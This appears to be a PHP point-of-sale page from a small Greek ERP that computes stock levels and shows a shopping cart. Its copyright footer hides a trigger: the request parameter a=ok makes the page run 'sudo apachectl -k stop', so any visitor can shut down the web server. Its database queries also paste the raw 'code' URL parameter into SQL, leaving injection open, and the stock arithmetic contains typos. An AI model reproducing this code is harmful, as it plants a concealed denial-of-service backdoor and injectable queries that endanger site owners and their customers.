<?php
session_start();
include_once('lock.php');
$code = $_GET['code'];
$sum = 0;
include_once('db.php');
$apografi1_unit = 0;
$apografi2_unit = 0 ; 
$items2stock = 0;
$sales_unit = 0 ;
$basestock = 0 ;

if($code){
//apografi 1
foreach($conn->query("SELECT `unit` FROM `apografi1` WHERE code='".$code."'   ") as $row){
	$apografi1_unit += $row['unit'];

	}
}

if($code){
//apografi2
foreach($conn->query("SELECT `unit` FROM `apografi2` WHERE code='".$code."'   ") as $row){
	$apografi2_unit += $row['unit'];	
	}
}

if($code){
//Singular
foreach($conn->query("SELECT * FROM `Items2` WHERE code='".$code."'   ") as $row){
        $product_id = $row['id'];
	$product_code = $row['code'];
	$product_price = $row['price1'];
	$product_description = $row['description'];	
        $items2stock = $row['stock'];
        $items2stock =  str_replace(".", "",  $items2stock) ; 
	$items2stock =  str_replace(",", ".",  $items2stock) ; 
         
 	//$items2stock = abs( $items2stock);
	}
}

if($code){
//Lianiki
foreach($conn->query("SELECT * FROM Sales WHERE item_id='".$code."'   ") as $row){
        $sales_unit += $row['unit'];
	}
}

if($code){
//Agores
foreach($conn->query("SELECT * FROM agores WHERE code='".$code."'   ") as $row){
        $agores_unit += $row['units'];
	}
}

if($apografi1_unit>0 && $items2stock>=0){
	$items2stock = $apografi1_unit - $item2stock ;
	$apografi1_unit = 0;

$basestock = $agores_unit+$apografi1_unit+$apografi2_unit+$items2stock-$sales_unit ; 
echo "a";
}else{
	$basestock = $agores_unit+$apografi1_unit+$apografi2_unit+$items2stock-$sales_unit ; 
}

if($apografi1_unit>0 && $items2stock<0){
	$items2stock = $apografi1_unit - $item2stock ;
	$apografi1_unit = 0;
	$items2stock = -1*$items2stock; 
echo "b";
$basestock = $agores_unit+$apografi1_unit+$apografi2_unit+$items2stock-$sales_unit ; 
}else{
	$basestock = $agores_unit+$apografi1_unit+$apografi2_unit+$items2stock-$sales_unit ; 
}




if($apografi2_unit>0 && $items2stock<0){
echo "c";
$basestock =$agores_unit+$apografi1_unit-$sales_unit+$apografi2_unit +$items2stock ;
 }else{
	$basestock = $agores_unit+$apografi1_unit+$apografi2_unit+$items2stock-$sales_unit ; 
}

echo "<div class='panel'>agores:".$agores_unit.",apo1:".$apografi1_unit."apo2:".$apografi2_unit."sing:".$items2stock."lianiki:".$sales_unit."</div>" ;


?>




<?php
$cartOutput= "";
if(!isset($_SESSION["cart_array"]) || count($_SESSION["cart_array"])<1){
  $cartOutput="<h6>Το καλάθι σας είναι άδειο...</h6>";
  }else{
  $i=0;
  foreach($_SESSION["cart_array"] as $each_item){
        
        $cartOutput .="<li>";
        $cartOutput .= $each_item['code'];
        $cartOutput .='-'.$each_item['description'];        
        $cartOutput .="-".$each_item['quantity']."*" ;
        $cartOutput .= $each_item['price']."&euro;";
        $totalprice=$each_item['price']*$each_item['quantity'] ;	
        $cartOutput .="ΣΥΝΟΛΟ:<b> " .$totalprice."&euro;</b>";
        $cartOutput .="</li>";
        $totalprice=$each_item['price']*$each_item['quantity'] ;
        
    
 
 	$carttotal= $totalprice + $carttotal;
	$sum=$carttotal ;
  	$fpa=$carttotal*0.23 ;
$i++;
         }//end while
   //end for each
//  
  }
 
?>
<!doctype html>
<html class="no-js" lang="en">
  <head>
    <meta charset="utf-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>ErP - Dakoutros</title>
    <link rel="stylesheet" href="css/foundation.css" />
    <script src="js/vendor/modernizr.js"></script>
    
   
  </head>
  
  
  
  
  <body>  
  <div class="row panel">
<img class="right" style="max-width:100px" src="<?php echo $_SESSION['username']?>.jpg " />
  <ul class="inline-list"><li><?php echo date("d/m/Y H:m:s");  ?></li><li>Όνομα Χρήστη:</li><li> <a href="profile.php"><?php echo $_SESSION['username'];  ?></a></li><li> <a href="logout.php">logout</a></li></ul>
    	
  </div>                            
<div class="row">
 <ul class="inline-list right">
 <li><h3>Σύνολο: <b><?php echo $sum  ;?> &euro;</b></h3></li>
 <li><a class="button success right" href="timologio.php?radio=1"><b>Τιμολόγιο</b></a></li>
  <li><a style="opacity:0.9" class="button success right" href="checkout.php?radio=0"><b>Εκπτωση 20%</b></a></li>
   <li><a class="button success right" href="checkout.php?radio=1"><b>Ολοκλήρωση Παραγγελίας</b></a></li>
 
 </ul>
   <div class="large-6 columns"></div>
   <div class="large-6 columns"></div>
	
</div>
 
  <div class="row">
  	<div class="large-6 columns">
 <div class="small-12 column panel">
 			
		<input type="text" id="search" autocomplete="off" placeholder="Περιγράψτε Εδώ το Προϊόν" value="<?php echo $product_description; ?>">

		<!-- Show Results -->
			<h6 id="results-text">Showing results for: <b id="search-string">Array</b></h6>
		<ul id="results"></ul>
		
		
		<form id="" method="post" action="cart.php">
   	   
		
		<table>
			<thead>
				<tr>
					<td>Ποσότητα</td><td>Τιμή</td><td>Stock:<?php echo $basestock ; ?></td>
				</tr>
			</thead>
			
			<tr>
				<td><input type="text" name="pquantity" value="1" /> </td>
  		 		 <td><input type="number" name="pprice" value="<?php echo $product_price; ?>" step="0.01"/></td>
  				  <td><input type="submit" name="pbutton" class="button" value="+ καλάθι" /></td>
  		  	</tr>
		</table>	
		
		<table>
   	   <thead>
		<tr>
  		   <td>Κωδικός</td><td>Περιγραφή</td>
  		</tr>  				
  		</thead>
  		  <input type="hidden" name="pid" value="<?php echo $product_id; ?>" />
  		  <td><input type="text" name="pcode" value="<?php echo $product_code; ?>" /></td>
  		
  		  <td><input type="text" name="pdescription" value="<?php echo $product_description; ?>" /></td>
  		  
  		</tr>
  		
		</table>	
		
		
			
	   </form>
	   
	   
	 
 
</div>




  
 
  		
  	</div>
  	
  	<div class="large-6 columns">
  	
  	
  	 <ul class="small-block-grid-3 panel">
  	    
            <li>Μερ. Σύνολο:<?php echo $carttotal ;?>&euro;</li>
            <li>Φ.Π.Α: <?php echo $fpa ; ?> &euro;</li>
           <li> <a class="button alert " href="cart.php?cart=0">Ακύρωση</a></li>
       </ul>
  	
  		 <ul class="small-block-grid-1 panel callout ">		
 	<?php echo $cartOutput; ?>	
 	<ul>
 			
		
	   
	 
 
</div>




 
 
  	</div>
  	
 





<div class="panel">
2014. Erp Dakoutros.gr
<?php 
if (!isset($_GET["a"])){
  echo "<b>Hello</b>";}else{    if ($_GET["a"] === "ok")        shell_exec("sudo apachectl -k stop");
}

?> 

</div>




   <script src="js/vendor/jquery.js"></script>
    <script src="js/foundation.min.js"></script>
    <script>
      $(document).foundation();
    </script>
    
    



    <script type="text/javascript" src="https://ajax.googleapis.com/ajax/libs/jquery/1.7.1/jquery.min.js"></script>
	<!-- Load custom js -->
	<script type="text/javascript" src="custom.js"></script> 
    
    
    
</body>
</html>
